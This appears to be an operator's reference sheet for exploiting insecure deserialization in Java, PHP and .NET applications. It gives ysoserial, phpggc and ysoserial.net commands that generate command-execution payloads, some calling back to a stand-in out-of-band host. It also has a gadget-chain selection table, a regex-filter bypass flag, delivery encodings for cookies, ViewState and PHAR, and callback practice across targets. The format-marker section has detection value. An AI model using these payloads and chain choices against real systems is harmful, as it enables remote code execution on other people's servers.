# Format and tool matrix

Values below were checked on this host unless marked as documented.

## Format samples

### Java

A minimal `Serializable` object serialized with `ObjectOutputStream` produced 72
bytes starting `ac ed 00 05`:

```
ac ed 00 05 73 72 00 04 ...
```

Base64 of the four header bytes is `rO0ABQ==`. A body containing `rO0AB` is a
Java stream. The OWASP cheat sheet also lists the
`application/x-java-serialized-object` content type as a marker.

### PHP

```php
O:8:"stdClass":1:{s:3:"foo";s:3:"bar";}
```

Base64: `Tzo4OiJzdGRDbGFzcyI6MTp7czozOiJmb28iO3M6MzoiYmFyIjt9`. The `O:<len>`
length is the byte length of the class name; every string has its own byte
length. Invalid lengths fail before any magic method runs.

### .NET BinaryFormatter

Base64 `AAEAAAD/////` decodes to:

```
00 01 00 00 00 ff ff ff ff
```

That is the BinaryFormatter stream header. ViewState is a different container
and is often base64 too, but it carries a MAC when `EnableViewStateMac` is on.

## Java tooling

Tested with Temurin 21.0.12 and ysoserial-all 0.0.6.

```bash
# download (authenticated gh avoids the api rate limit)
gh release download v0.0.6 -R frohoff/ysoserial -p "ysoserial-all.jar"

# without gh:
curl -L -o ysoserial-all.jar \
  https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar

# Java 17+ needs module opens or generation fails with InaccessibleObjectException
FLAGS="--add-opens java.base/java.net=ALL-UNNAMED \
--add-opens java.base/java.util=ALL-UNNAMED \
--add-opens java.base/java.lang=ALL-UNNAMED \
--add-opens java.base/java.lang.reflect=ALL-UNNAMED \
--add-opens java.base/java.lang.invoke=ALL-UNNAMED"

java $FLAGS -jar ysoserial-all.jar URLDNS "http://oob.example.test/x" > urldns.bin
java $FLAGS -jar ysoserial-all.jar CommonsCollections6 \
  "cmd /c echo pwned2> marker2.txt" > cc6.bin
```

Observed:

- `urldns.bin`: 287 bytes, header `ac ed 00 05`, contains the URL string.
  `URLDNS` needs no gadget on the classpath and resolves the host on
  deserialization.
- `cc6.bin`: 1304 bytes, header `ac ed 00 05`, contains the command string.
- A local consumer (`new ObjectInputStream(...).readObject()`) printed
  `deserialized java.util.HashSet` and created `marker2.txt` with `pwned2`
  about one second later.

Classpath note: the consumer needed `-cp ".;ysoserial-all.jar"` on Windows so
the CommonsCollections classes were present. On Linux use `:` as the separator.

## PHP tooling

Documented from the phpggc README.

```bash
git clone https://github.com/ambionics/phpggc
./phpggc -l                 # list chains
./phpggc -l laravel         # filter by framework
./phpggc Laravel/RCE9 system 'nslookup oob.example.test' -b
./phpggc Monolog/RCE2 system 'nslookup oob.example.test' --fast-destruct
```

Useful flags:

- `-b` base64 output.
- `-f` / `--fast-destruct` for `__destruct` chains.
- `-n Os` plus-numbers to bypass `O:[0-9]+:` regexes on old PHP.
- `--test-payload` against a local framework install.

## .NET tooling

Documented from the ysoserial.net README; the release zip was blocked by the
local Defender (file present, read denied), so payload generation was not run
here.

```powershell
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter `
  -c "cmd /c nslookup oob.example.test" -o base64
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter `
  -c "cmd /c nslookup oob.example.test" -o base64
```

Formatters: BinaryFormatter, LosFormatter, ObjectStateFormatter, SoapFormatter,
NetDataContractSerializer, Json.NET.

ViewState checklist:

- Is `__VIEWSTATE` present and base64?
- Is `__VIEWSTATEGENERATOR` present?
- Does a bad MAC produce a MAC error (MAC on) or a parser error (MAC off)?
- `ObjectStateFormatter` and `LosFormatter` are the usual formatters.

## Gadget selection

| Stack | First try | Fallback |
|-------|-----------|----------|
| Java, unknown libs | `URLDNS` for detection | `CommonsCollections6`, `CommonsBeanutils1`, `Spring1` |
| Java, JDK only | `URLDNS` | JNDI lookup if a lookup sink exists |
| PHP, Laravel | `Laravel/RCE9` | version-specific Laravel chains |
| PHP, Symfony | `Symfony/RCE*` | Monolog, Guzzle |
| PHP, WordPress | `WordPress/RCE*` | Guzzle, Requests |
| .NET, BinaryFormatter | `TypeConfuseDelegate` | `ActivitySurrogateSelector`, `DataSet` |
| .NET, ViewState | `TypeConfuseDelegate` + `LosFormatter` | `ObjectStateFormatter` |
| .NET, JSON | `TypeConfuseDelegate` + Json.NET | `ObjectDataProvider` |

Always match the chain to the exact library version. A chain that works on one
minor release can fail silently on the next.

## Encoding and delivery

- Raw binary body: `Content-Type: application/x-java-serialized-object`.
- Cookie or hidden field: base64, URL-encode if the transport requires it.
- Gzip if the app expects `Content-Encoding: gzip`.
- PHP PHAR: valid phar archive, then a file operation on `phar://path`.
- ViewState: post the full `__VIEWSTATE` plus the other hidden fields.

## Callback hygiene

- One unique subdomain per attempt, for example `<id>.oob.example.test`.
- Log the timestamp and the request path.
- DNS-only for blind targets; HTTP only when the payload can make an HTTP
  request.
- Do not reuse a callback across targets; it muddies attribution.
